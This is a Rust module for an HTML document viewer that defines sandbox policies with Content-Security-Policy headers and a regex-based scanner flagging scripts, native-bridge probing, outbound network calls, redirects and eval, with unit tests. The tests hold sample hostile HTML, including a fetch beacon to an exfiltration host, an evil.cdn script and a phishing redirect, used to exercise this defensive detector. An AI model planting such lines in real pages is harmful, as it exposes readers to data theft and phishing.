use crate::localization::FolioL10n;
use regex::Regex;
use serde::{Deserialize, Serialize};
use std::collections::{BTreeSet, HashMap};
use std::sync::OnceLock;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum DocumentSecurityPolicy {
    Isolated,
    ScriptsOnly,
    Trusted,
}

impl DocumentSecurityPolicy {
    pub fn all_cases() -> [Self; 3] {
        [Self::Isolated, Self::ScriptsOnly, Self::Trusted]
    }

    pub fn id(&self) -> &'static str {
        match self {
            Self::Isolated => "isolated",
            Self::ScriptsOnly => "scriptsOnly",
            Self::Trusted => "trusted",
        }
    }

    pub fn allows_page_javascript(&self) -> bool {
        match self {
            Self::Isolated => false,
            Self::ScriptsOnly | Self::Trusted => true,
        }
    }

    pub fn allows_external_network(&self) -> bool {
        match self {
            Self::Isolated | Self::ScriptsOnly => false,
            Self::Trusted => true,
        }
    }

    pub fn title(&self) -> String {
        match self {
            Self::Isolated => FolioL10n::text("安全隔离", "Isolated"),
            Self::ScriptsOnly => FolioL10n::text("仅放行本地脚本", "Scripts Only"),
            Self::Trusted => FolioL10n::text("信任此文件", "Trust Document"),
        }
    }

    pub fn detail_description(&self) -> String {
        match self {
            Self::Isolated => FolioL10n::text(
                "禁用页面脚本与外部联网，仅渲染本地安全内容",
                "Disable page scripts and external networking, only rendering safe local content",
            ),
            Self::ScriptsOnly => FolioL10n::text(
                "允许本地交互脚本（目录/图表），继续禁止所有外网请求",
                "Allow local interactive scripts (TOC/charts) while blocking all external network requests",
            ),
            Self::Trusted => FolioL10n::text(
                "放行页面脚本与外链图片/字体/视频，原生桥仍受隔离保护",
                "Allow page scripts and external images/fonts/media; native bridge remains isolated",
            ),
        }
    }

    pub fn symbol_name(&self) -> &'static str {
        match self {
            Self::Isolated => "lock.shield.fill",
            Self::ScriptsOnly => "shield.lefthalf.filled",
            Self::Trusted => "checkmark.shield",
        }
    }

    /// 返回需注入 HTTP 响应头的 Content-Security-Policy；`Trusted` 返回 `None`
    pub fn content_security_policy_header(&self) -> Option<&'static str> {
        match self {
            Self::Isolated => Some(
                "default-src 'none'; img-src 'self' folio-doc: data: blob:; style-src 'self' folio-doc: 'unsafe-inline' data:; font-src 'self' folio-doc: data:; media-src 'self' folio-doc: data: blob:; script-src 'none'; connect-src 'none'; frame-src 'none'; object-src 'none'; form-action 'none'; base-uri 'self' folio-doc:;",
            ),
            Self::ScriptsOnly => Some(
                "default-src 'none'; img-src 'self' folio-doc: data: blob:; style-src 'self' folio-doc: 'unsafe-inline' data:; font-src 'self' folio-doc: data:; media-src 'self' folio-doc: data: blob:; script-src 'self' folio-doc: 'unsafe-inline' 'unsafe-eval' blob:; connect-src 'none'; frame-src 'none'; object-src 'none'; form-action 'none'; base-uri 'self' folio-doc:;",
            ),
            Self::Trusted => None,
        }
    }

    /// 隔离或禁网模式下允许通过 `folio-doc:` 相对路径加载的安全静态子资源扩展名判断
    pub fn is_safe_relative_asset_extension(ext: &str) -> bool {
        let trimmed = ext.trim().to_ascii_lowercase();
        let clean_ext = trimmed.strip_prefix('.').unwrap_or(&trimmed);
        if clean_ext.is_empty() {
            return false;
        }
        matches!(
            clean_ext,
            "png"
                | "jpg"
                | "jpeg"
                | "gif"
                | "webp"
                | "svg"
                | "avif"
                | "bmp"
                | "ico"
                | "css"
                | "js"
                | "mjs"
                | "woff"
                | "woff2"
                | "ttf"
                | "otf"
                | "mp4"
                | "webm"
                | "ogg"
                | "mp3"
                | "wav"
                | "m4a"
        )
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, PartialOrd, Ord, Hash, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum SecurityRiskSeverity {
    Low = 1,
    Medium = 2,
    High = 3,
}

impl SecurityRiskSeverity {
    pub fn display_title(&self) -> String {
        match self {
            Self::Low => FolioL10n::text("低风险", "Low Risk"),
            Self::Medium => FolioL10n::text("中风险", "Medium Risk"),
            Self::High => FolioL10n::text("高风险", "High Risk"),
        }
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub enum SecurityFindingKind {
    BridgeAccessAttempt,
    ExternalScript,
    NetworkExfiltrationAPI,
    AutoRedirectOrPopup,
    ExternalFormSubmission,
    ExternalIframeOrObject,
    DynamicCodeExecution,
    ExternalResource,
    InlineScriptOrHandler,
}

impl SecurityFindingKind {
    pub fn all_cases() -> [Self; 9] {
        [
            Self::BridgeAccessAttempt,
            Self::ExternalScript,
            Self::NetworkExfiltrationAPI,
            Self::AutoRedirectOrPopup,
            Self::ExternalFormSubmission,
            Self::ExternalIframeOrObject,
            Self::DynamicCodeExecution,
            Self::ExternalResource,
            Self::InlineScriptOrHandler,
        ]
    }

    pub fn raw_value(&self) -> &'static str {
        match self {
            Self::BridgeAccessAttempt => "bridgeAccessAttempt",
            Self::ExternalScript => "externalScript",
            Self::NetworkExfiltrationAPI => "networkExfiltrationAPI",
            Self::AutoRedirectOrPopup => "autoRedirectOrPopup",
            Self::ExternalFormSubmission => "externalFormSubmission",
            Self::ExternalIframeOrObject => "externalIframeOrObject",
            Self::DynamicCodeExecution => "dynamicCodeExecution",
            Self::ExternalResource => "externalResource",
            Self::InlineScriptOrHandler => "inlineScriptOrHandler",
        }
    }

    pub fn id(&self) -> &'static str {
        self.raw_value()
    }

    pub fn default_severity(&self) -> SecurityRiskSeverity {
        match self {
            Self::BridgeAccessAttempt
            | Self::ExternalScript
            | Self::NetworkExfiltrationAPI
            | Self::AutoRedirectOrPopup => SecurityRiskSeverity::High,
            Self::ExternalFormSubmission
            | Self::ExternalIframeOrObject
            | Self::DynamicCodeExecution
            | Self::ExternalResource => SecurityRiskSeverity::Medium,
            Self::InlineScriptOrHandler => SecurityRiskSeverity::Low,
        }
    }

    pub fn default_title(&self) -> String {
        match self {
            Self::BridgeAccessAttempt => FolioL10n::text("原生应用桥探测", "Native Bridge Access Attempt"),
            Self::ExternalScript => FolioL10n::text("外部远程脚本", "External Script"),
            Self::NetworkExfiltrationAPI => FolioL10n::text("外发网络请求 API", "Network Request API"),
            Self::AutoRedirectOrPopup => FolioL10n::text("自动重定向或弹窗", "Automatic Redirect or Popup"),
            Self::ExternalFormSubmission => FolioL10n::text("外部表单提交", "External Form Submission"),
            Self::ExternalIframeOrObject => {
                FolioL10n::text("外部嵌入框架或对象", "External Embedded Frame or Object")
            }
            Self::DynamicCodeExecution => FolioL10n::text("动态代码执行", "Dynamic Code Execution"),
            Self::ExternalResource => FolioL10n::text("外部静态网络资源", "External Static Resource"),
            Self::InlineScriptOrHandler => {
                FolioL10n::text("页面内嵌脚本或事件", "Inline Script or Event Handler")
            }
        }
    }

    pub fn default_detail(&self) -> String {
        match self {
            Self::BridgeAccessAttempt => FolioL10n::text(
                "页面脚本尝试访问原生宿主环境接口",
                "Page script attempted to access native host environment interfaces",
            ),
            Self::ExternalScript => FolioL10n::text(
                "页面引用了外部网络脚本文件",
                "Page references external remote script files",
            ),
            Self::NetworkExfiltrationAPI => FolioL10n::text(
                "脚本包含主动网络通信或数据外发调用",
                "Script contains active network communication or data exfiltration calls",
            ),
            Self::AutoRedirectOrPopup => FolioL10n::text(
                "页面包含自动跳转、弹窗打开或定时刷新指令",
                "Page contains automatic redirection, popup, or refresh directives",
            ),
            Self::ExternalFormSubmission => FolioL10n::text(
                "表单 action 指向外部远程服务器",
                "Form action points to an external remote server",
            ),
            Self::ExternalIframeOrObject => FolioL10n::text(
                "页面嵌入了外部 iframe 或媒体对象",
                "Page embeds external iframes or media objects",
            ),
            Self::DynamicCodeExecution => FolioL10n::text(
                "脚本使用了 eval 或动态代码构造器",
                "Script uses eval or dynamic code constructors",
            ),
            Self::ExternalResource => FolioL10n::text(
                "页面引用了外部图片、样式表、字体或多媒体资源",
                "Page references external images, stylesheets, fonts, or multimedia",
            ),
            Self::InlineScriptOrHandler => FolioL10n::text(
                "页面包含本地脚本块或 HTML 内联事件监听器",
                "Page contains local script blocks or inline HTML event listeners",
            ),
        }
    }
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct SecurityFinding {
    pub id: String,
    pub kind: SecurityFindingKind,
    pub severity: SecurityRiskSeverity,
    pub title: String,
    pub detail: String,
    pub count: usize,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase")]
pub struct HTMLSecurityReport {
    pub findings: Vec<SecurityFinding>,
    pub external_domains: Vec<String>,
    pub highest_severity: Option<SecurityRiskSeverity>,
}

impl HTMLSecurityReport {
    pub fn new(findings: Vec<SecurityFinding>, external_domains: Vec<String>) -> Self {
        let highest_severity = findings.iter().map(|f| f.severity).max();
        Self {
            findings,
            external_domains,
            highest_severity,
        }
    }

    pub fn is_clean(&self) -> bool {
        self.findings.is_empty()
    }

    /// 只要检出任意风险项（高/中/低），首次打开时均需提示确认（纯静态无风险文档不弹窗）
    pub fn requires_user_prompt(&self) -> bool {
        !self.findings.is_empty()
    }

    pub fn summary_title(&self) -> String {
        match self.highest_severity {
            None => FolioL10n::text("未发现安全风险", "No security risks detected"),
            Some(SecurityRiskSeverity::High) => {
                FolioL10n::text("检测到高风险活动内容", "High-risk active content detected")
            }
            Some(SecurityRiskSeverity::Medium) => FolioL10n::text(
                "检测到外部联网或嵌入内容",
                "External network or embedded content detected",
            ),
            Some(SecurityRiskSeverity::Low) => {
                FolioL10n::text("检测到页面内嵌脚本", "Inline script detected")
            }
        }
    }
}

fn comment_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"<!--[\s\S]*?-->").expect("valid comment regex"))
}

fn script_tag_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)<script\b([^>]*)(?:>([\s\S]*?)</script\s*>|\/>)")
            .expect("valid script_tag regex")
    })
}

fn script_type_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\btype\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))"#)
            .expect("valid script_type regex")
    })
}

fn script_src_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)\bsrc\s*=\s*(?:"\s*([^"'\s>]+)\s*"|'\s*([^"'\s>]+)\s*'|([^\s>]+))"#)
            .expect("valid script_src regex")
    })
}

fn event_handler_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)\b(on(?:error|load|click|mouseover|focus|submit|input|change|animationstart))\s*=\s*(?:"([^"]*)"|'([^']*)'|([^\s>]+))"#,
        )
        .expect("valid event_handler regex")
    })
}

fn js_href_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)\bhref\s*=\s*(?:"\s*javascript:([^"]*)"|'\s*javascript:([^']*)'|javascript:([^\s>]+))"#,
        )
        .expect("valid js_href regex")
    })
}

fn bridge_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"\bfolioBridge\b|\bwebkit\.messageHandlers\b|\b__folioAPI\b")
            .expect("valid bridge regex")
    })
}

fn network_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"\bfetch\s*\(|\bXMLHttpRequest\b|\bsendBeacon\s*\(|\bnew\s+WebSocket\s*\(|\bnew\s+EventSource\s*\(",
        )
        .expect("valid network regex")
    })
}

fn redirect_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r"\bwindow\.location\b|\bdocument\.location\b|\blocation\.href\s*=|\blocation\.replace\s*\(|\blocation\.assign\s*\(|\bwindow\.open\s*\(",
        )
        .expect("valid redirect regex")
    })
}

fn dynamic_exec_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"\beval\s*\(|\bnew\s+Function\s*\(|\bdocument\.write\s*\(")
            .expect("valid dynamic_exec regex")
    })
}

fn meta_refresh_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r#"(?i)<meta\b[^>]*http-equiv\s*=\s*["']?refresh["']?"#)
            .expect("valid meta_refresh regex")
    })
}

fn form_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)<form\b([^>]*)>").expect("valid form regex"))
}

fn form_action_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)\baction\s*=\s*(?:"\s*((?:https?:|//)[^"'\s>]+)\s*"|'\s*((?:https?:|//)[^"'\s>]+)\s*'|((?:https?:|//)[^\s>]+))"#,
        )
        .expect("valid form_action regex")
    })
}

fn embed_tag_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)<(iframe|object|embed)\b([^>]*)>").expect("valid embed_tag regex")
    })
}

fn embed_attr_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)\b(src|data)\s*=\s*(?:"\s*((?:https?:|//)[^"'\s>]+)\s*"|'\s*((?:https?:|//)[^"'\s>]+)\s*'|((?:https?:|//)[^\s>]+))"#,
        )
        .expect("valid embed_attr regex")
    })
}

fn resource_tag_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(r"(?i)<(img|link|source|video|audio|track)\b([^>]*)>")
            .expect("valid resource_tag regex")
    })
}

fn resource_attr_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)\b(src|href|poster)\s*=\s*(?:"\s*(https?://[^"'\s>]+|//[^"'\s>]+)\s*"|'\s*(https?://[^"'\s>]+|//[^"'\s>]+)\s*'|(https?://[^"'\s>]+|//[^"'\s>]+))"#,
        )
        .expect("valid resource_attr regex")
    })
}

fn css_url_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| {
        Regex::new(
            r#"(?i)(?:@import\s+(?:url\(\s*)?["']|url\(\s*["']?)(https?://[^"'\)\s]+|//[^"'\)\s]+)"#,
        )
        .expect("valid css_url regex")
    })
}

fn domain_regex() -> &'static Regex {
    static RE: OnceLock<Regex> = OnceLock::new();
    RE.get_or_init(|| Regex::new(r"(?i)^https?://([^/?#:\s]+)").expect("valid domain regex"))
}

pub struct HTMLSecurityScanner;

impl HTMLSecurityScanner {
    pub fn scan(html: &str) -> HTMLSecurityReport {
        // 第一步去注释：先移除 HTML 注释 <!--[\s\S]*?-->，避免被注释掉的 <script> 或外链误报
        let decommented = comment_regex().replace_all(html, "");

        let mut external_domains = BTreeSet::new();
        let mut counts: HashMap<SecurityFindingKind, usize> = HashMap::new();
        let mut script_bodies_to_scan: Vec<String> = Vec::new();

        let increment = |counts: &mut HashMap<SecurityFindingKind, usize>,
                         kind: SecurityFindingKind,
                         amount: usize| {
            *counts.entry(kind).or_insert(0) += amount;
        };

        // 第二步提取 <script> 块内容与属性
        for caps in script_tag_regex().captures_iter(&decommented) {
            let attrs = caps.get(1).map(|m| m.as_str()).unwrap_or("");
            let body = caps.get(2).map(|m| m.as_str()).unwrap_or("");

            // 忽略纯数据脚本类型：application/json、application/ld+json、text/template 等
            if let Some(type_caps) = script_type_regex().captures(attrs) {
                let type_val = type_caps
                    .get(1)
                    .or_else(|| type_caps.get(2))
                    .or_else(|| type_caps.get(3))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                if Self::is_data_script_type(type_val) {
                    continue;
                }
            }

            // 检查外部远程脚本 src
            if let Some(src_caps) = script_src_regex().captures(attrs) {
                let src_val = src_caps
                    .get(1)
                    .or_else(|| src_caps.get(2))
                    .or_else(|| src_caps.get(3))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                let trimmed_src = src_val.trim();
                let lower_src = trimmed_src.to_ascii_lowercase();
                if lower_src.starts_with("http://")
                    || lower_src.starts_with("https://")
                    || trimmed_src.starts_with("//")
                {
                    increment(&mut counts, SecurityFindingKind::ExternalScript, 1);
                    if let Some(domain) = Self::extract_domain(trimmed_src) {
                        external_domains.insert(domain);
                    }
                }
            }

            // 检查非空内联体
            let trimmed_body = body.trim();
            if !trimmed_body.is_empty() {
                increment(&mut counts, SecurityFindingKind::InlineScriptOrHandler, 1);
                script_bodies_to_scan.push(trimmed_body.to_string());
            }
        }

        // 内联事件处理器与 javascript: href
        for caps in event_handler_regex().captures_iter(&decommented) {
            increment(&mut counts, SecurityFindingKind::InlineScriptOrHandler, 1);
            let handler_code = caps
                .get(2)
                .or_else(|| caps.get(3))
                .or_else(|| caps.get(4))
                .map(|m| m.as_str())
                .unwrap_or("");
            if !handler_code.is_empty() {
                script_bodies_to_scan.push(handler_code.to_string());
            }
        }

        for caps in js_href_regex().captures_iter(&decommented) {
            increment(&mut counts, SecurityFindingKind::InlineScriptOrHandler, 1);
            let handler_code = caps
                .get(1)
                .or_else(|| caps.get(2))
                .or_else(|| caps.get(3))
                .map(|m| m.as_str())
                .unwrap_or("");
            if !handler_code.is_empty() {
                script_bodies_to_scan.push(handler_code.to_string());
            }
        }

        // 在可执行脚本体内与事件处理器内扫描高/中风险特征
        for code in &script_bodies_to_scan {
            let bridge_matches = bridge_regex().find_iter(code).count();
            if bridge_matches > 0 {
                increment(
                    &mut counts,
                    SecurityFindingKind::BridgeAccessAttempt,
                    bridge_matches,
                );
            }

            let network_matches = network_regex().find_iter(code).count();
            if network_matches > 0 {
                increment(
                    &mut counts,
                    SecurityFindingKind::NetworkExfiltrationAPI,
                    network_matches,
                );
            }

            let redirect_matches = redirect_regex().find_iter(code).count();
            if redirect_matches > 0 {
                increment(
                    &mut counts,
                    SecurityFindingKind::AutoRedirectOrPopup,
                    redirect_matches,
                );
            }

            let dynamic_exec_matches = dynamic_exec_regex().find_iter(code).count();
            if dynamic_exec_matches > 0 {
                increment(
                    &mut counts,
                    SecurityFindingKind::DynamicCodeExecution,
                    dynamic_exec_matches,
                );
            }
        }

        // 第三步页面标签级扫描
        // 1. <meta http-equiv="refresh"> -> 合并记入 AutoRedirectOrPopup (High)
        let meta_refresh_count = meta_refresh_regex().find_iter(&decommented).count();
        if meta_refresh_count > 0 {
            increment(
                &mut counts,
                SecurityFindingKind::AutoRedirectOrPopup,
                meta_refresh_count,
            );
        }

        // 2. <form action="https://..."> -> ExternalFormSubmission (Medium)
        for caps in form_regex().captures_iter(&decommented) {
            let Some(attrs) = caps.get(1).map(|m| m.as_str()) else {
                continue;
            };
            for a_caps in form_action_regex().captures_iter(attrs) {
                increment(&mut counts, SecurityFindingKind::ExternalFormSubmission, 1);
                let url_str = a_caps
                    .get(1)
                    .or_else(|| a_caps.get(2))
                    .or_else(|| a_caps.get(3))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                if let Some(domain) = Self::extract_domain(url_str) {
                    external_domains.insert(domain);
                }
            }
        }

        // 3. <(iframe|object|embed)...> -> ExternalIframeOrObject (Medium)
        for caps in embed_tag_regex().captures_iter(&decommented) {
            let Some(attrs) = caps.get(2).map(|m| m.as_str()) else {
                continue;
            };
            for a_caps in embed_attr_regex().captures_iter(attrs) {
                increment(&mut counts, SecurityFindingKind::ExternalIframeOrObject, 1);
                let url_str = a_caps
                    .get(2)
                    .or_else(|| a_caps.get(3))
                    .or_else(|| a_caps.get(4))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                if let Some(domain) = Self::extract_domain(url_str) {
                    external_domains.insert(domain);
                }
            }
        }

        // 4. 外部资源引用（img, link, source, video, audio, track 与 CSS 中的 url / @import）
        for caps in resource_tag_regex().captures_iter(&decommented) {
            let Some(attrs) = caps.get(2).map(|m| m.as_str()) else {
                continue;
            };
            for a_caps in resource_attr_regex().captures_iter(attrs) {
                increment(&mut counts, SecurityFindingKind::ExternalResource, 1);
                let url_str = a_caps
                    .get(2)
                    .or_else(|| a_caps.get(3))
                    .or_else(|| a_caps.get(4))
                    .map(|m| m.as_str())
                    .unwrap_or("");
                if let Some(domain) = Self::extract_domain(url_str) {
                    external_domains.insert(domain);
                }
            }
        }

        // CSS 中的 url(...) 与 @import
        for caps in css_url_regex().captures_iter(&decommented) {
            increment(&mut counts, SecurityFindingKind::ExternalResource, 1);
            if let Some(url_str) = caps.get(1).map(|m| m.as_str()) {
                if let Some(domain) = Self::extract_domain(url_str) {
                    external_domains.insert(domain);
                }
            }
        }

        // 第四步排序与去重
        let all_cases = SecurityFindingKind::all_cases();
        let kind_order: HashMap<SecurityFindingKind, usize> = all_cases
            .iter()
            .copied()
            .enumerate()
            .map(|(idx, kind)| (kind, idx))
            .collect();

        let mut findings = Vec::new();
        for kind in all_cases {
            if let Some(&count) = counts.get(&kind) {
                if count > 0 {
                    findings.push(SecurityFinding {
                        id: kind.raw_value().to_string(),
                        kind,
                        severity: kind.default_severity(),
                        title: kind.default_title(),
                        detail: kind.default_detail(),
                        count,
                    });
                }
            }
        }

        findings.sort_by(|f1, f2| {
            f2.severity.cmp(&f1.severity).then_with(|| {
                let o1 = kind_order.get(&f1.kind).copied().unwrap_or(0);
                let o2 = kind_order.get(&f2.kind).copied().unwrap_or(0);
                o1.cmp(&o2)
            })
        });

        let sorted_domains: Vec<String> = external_domains.into_iter().collect();
        HTMLSecurityReport::new(findings, sorted_domains)
    }

    fn is_data_script_type(script_type: &str) -> bool {
        let t = script_type.trim().to_ascii_lowercase();
        t.contains("json") || t.contains("template") || t == "text/html" || t == "text/plain"
    }

    fn extract_domain(raw_url: &str) -> Option<String> {
        let mut s = raw_url.trim().to_string();
        if s.is_empty() {
            return None;
        }
        if s.starts_with("//") {
            s = format!("https:{}", s);
        }
        let lower = s.to_ascii_lowercase();
        if !lower.starts_with("http://") && !lower.starts_with("https://") {
            return None;
        }
        if let Some(caps) = domain_regex().captures(&s) {
            if let Some(m) = caps.get(1) {
                let host = m.as_str().trim().to_ascii_lowercase();
                if !host.is_empty() {
                    return Some(host);
                }
            }
        }
        None
    }
}

#[cfg(test)]
mod tests {
    use super::{
        DocumentSecurityPolicy, HTMLSecurityScanner, SecurityFindingKind, SecurityRiskSeverity,
    };
    use crate::localization::{AppLanguage, FolioL10n};
    use std::collections::HashSet;

    #[test]
    fn test_clean_static_html_and_external_anchor_links_produce_zero_findings() {
        FolioL10n::with_language(AppLanguage::SimplifiedChinese, || {
            let clean_html = r#"<!DOCTYPE html>
<html>
<head>
    <title>纯静态测试文档</title>
    <!-- <script>fetch("https://evil.com")</script> -->
    <script type="application/json">{"key": "value", "target": "https://data.com"}</script>
    <script type="application/ld+json">{"@context": "https://schema.org"}</script>
    <script type="text/template"><div>{{content}}</div></script>
</head>
<body>
    <h1>欢迎阅读</h1>
    <p>外部参考：<a href="https://example.com/manual">官方手册</a></p>
    <img src="data:image/png;base64,iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNk+M9QDwADhgGAWjR9awAAAABJRU5ErkJggg==" alt="数据图">
    <img src="folio-doc:local_image.png" alt="本地图片">
    <p>文中出现 fetch() 或 window.location 等词汇不应被误判为可执行威胁。</p>
</body>
</html>"#;

            let report = HTMLSecurityScanner::scan(clean_html);

            assert!(report.is_clean());
            assert!(!report.requires_user_prompt());
            assert!(report.external_domains.is_empty());
            assert!(report.findings.is_empty());
            assert_eq!(report.highest_severity, None);
            assert_eq!(report.summary_title(), "未发现安全风险");
        });
    }

    #[test]
    fn test_detects_high_severity_threats_and_bridge_probing() {
        FolioL10n::with_language(AppLanguage::SimplifiedChinese, || {
            let threat_html = r#"<!DOCTYPE html>
<html>
<head>
    <meta http-equiv="refresh" content="3;url=https://evil.cdn/landing">
    <script src="https://evil.cdn/x.js"></script>
</head>
<body>
    <script>
        folioBridge.postMessage({ action: "probe" });
        window.webkit.messageHandlers.native.postMessage("test");
        fetch("https://exfiltrate.org/beacon");
        window.location = "https://evil.cdn/phish";
    </script>
</body>
</html>"#;

            let report = HTMLSecurityScanner::scan(threat_html);

            assert!(!report.is_clean());
            assert!(report.requires_user_prompt());
            assert_eq!(report.highest_severity, Some(SecurityRiskSeverity::High));
            assert_eq!(report.summary_title(), "检测到高风险活动内容");
            assert!(report.external_domains.contains(&"evil.cdn".to_string()));

            let kinds: HashSet<SecurityFindingKind> =
                report.findings.iter().map(|f| f.kind).collect();
            assert!(kinds.contains(&SecurityFindingKind::BridgeAccessAttempt));
            assert!(kinds.contains(&SecurityFindingKind::ExternalScript));
            assert!(kinds.contains(&SecurityFindingKind::NetworkExfiltrationAPI));
            assert!(kinds.contains(&SecurityFindingKind::AutoRedirectOrPopup));

            // 验证高风险条目排在最前
            let first = report.findings.first().expect("must have findings");
            assert_eq!(first.severity, SecurityRiskSeverity::High);
        });
    }

    #[test]
    fn test_detects_medium_external_resources_iframes_forms_and_low_local_script() {
        FolioL10n::with_language(AppLanguage::SimplifiedChinese, || {
            let medium_html = r#"<!DOCTYPE html>
<html>
<head>
    <style>
        @import url("https://assets.cdn.com/theme.css");
        body {
            background: url('https://assets.cdn.com/bg.png');
        }
    </style>
</head>
<body>
    <img src="https://assets.cdn.com/logo.png" alt="logo">
    <iframe src="https://embed.player.org/frame"></iframe>
    <form action="https://forms.remote.net/submit" method="POST"></form>
</body>
</html>"#;

            let medium_report = HTMLSecurityScanner::scan(medium_html);

            assert!(!medium_report.is_clean());
            assert_eq!(
                medium_report.highest_severity,
                Some(SecurityRiskSeverity::Medium)
            );
            assert_eq!(medium_report.summary_title(), "检测到外部联网或嵌入内容");
            assert_eq!(
                medium_report.external_domains,
                vec![
                    "assets.cdn.com".to_string(),
                    "embed.player.org".to_string(),
                    "forms.remote.net".to_string()
                ]
            );

            let medium_kinds: HashSet<SecurityFindingKind> =
                medium_report.findings.iter().map(|f| f.kind).collect();
            assert!(medium_kinds.contains(&SecurityFindingKind::ExternalResource));
            assert!(medium_kinds.contains(&SecurityFindingKind::ExternalIframeOrObject));
            assert!(medium_kinds.contains(&SecurityFindingKind::ExternalFormSubmission));

            // 纯本地交互脚本仅检出 Low
            let local_script_html = r#"<!DOCTYPE html>
<html>
<head><title>纯本地交互</title></head>
<body>
    <div id="chart"></div>
    <script>
        const x = 1;
        const y = x + 1;
    </script>
</body>
</html>"#;

            let local_report = HTMLSecurityScanner::scan(local_script_html);

            assert!(!local_report.is_clean());
            assert!(local_report.requires_user_prompt());
            assert_eq!(
                local_report.highest_severity,
                Some(SecurityRiskSeverity::Low)
            );
            assert_eq!(local_report.summary_title(), "检测到页面内嵌脚本");
            assert!(local_report.external_domains.is_empty());
            assert_eq!(local_report.findings.len(), 1);
            assert_eq!(
                local_report.findings[0].kind,
                SecurityFindingKind::InlineScriptOrHandler
            );
            assert_eq!(
                local_report.findings[0].severity,
                SecurityRiskSeverity::Low
            );
        });
    }

    #[test]
    fn test_csp_headers_and_safe_relative_asset_extension_whitelist() {
        let isolated_csp = DocumentSecurityPolicy::Isolated
            .content_security_policy_header()
            .expect("isolated must have CSP");
        assert!(isolated_csp.contains("script-src 'none'"));
        assert!(isolated_csp.contains("connect-src 'none'"));

        let scripts_only_csp = DocumentSecurityPolicy::ScriptsOnly
            .content_security_policy_header()
            .expect("scriptsOnly must have CSP");
        assert!(scripts_only_csp.contains("script-src 'self' folio-doc:"));
        assert!(scripts_only_csp.contains("connect-src 'none'"));

        assert_eq!(
            DocumentSecurityPolicy::Trusted.content_security_policy_header(),
            None
        );

        let safe_list = [
            "png", ".png", "PNG", "jpg", "jpeg", "css", ".CSS", "js", "mjs", "woff2", "mp4",
            "webp", "svg",
        ];
        for ext in safe_list {
            assert!(
                DocumentSecurityPolicy::is_safe_relative_asset_extension(ext),
                "expected safe ext: {}",
                ext
            );
        }

        let dangerous_or_non_static_list = [
            "env", ".env", "json", ".json", "key", "txt", "md", "sh", "py", "pem", "plist", "db",
            "sqlite", "", "   ", ".",
        ];
        for ext in dangerous_or_non_static_list {
            assert!(
                !DocumentSecurityPolicy::is_safe_relative_asset_extension(ext),
                "expected unsafe ext: {}",
                ext
            );
        }

        assert!(!DocumentSecurityPolicy::Isolated.allows_page_javascript());
        assert!(!DocumentSecurityPolicy::Isolated.allows_external_network());

        assert!(DocumentSecurityPolicy::ScriptsOnly.allows_page_javascript());
        assert!(!DocumentSecurityPolicy::ScriptsOnly.allows_external_network());

        assert!(DocumentSecurityPolicy::Trusted.allows_page_javascript());
        assert!(DocumentSecurityPolicy::Trusted.allows_external_network());

        assert_eq!(
            SecurityFindingKind::NetworkExfiltrationAPI.raw_value(),
            "networkExfiltrationAPI"
        );
        assert!(SecurityRiskSeverity::Low < SecurityRiskSeverity::Medium);
        assert!(SecurityRiskSeverity::Medium < SecurityRiskSeverity::High);
    }
}
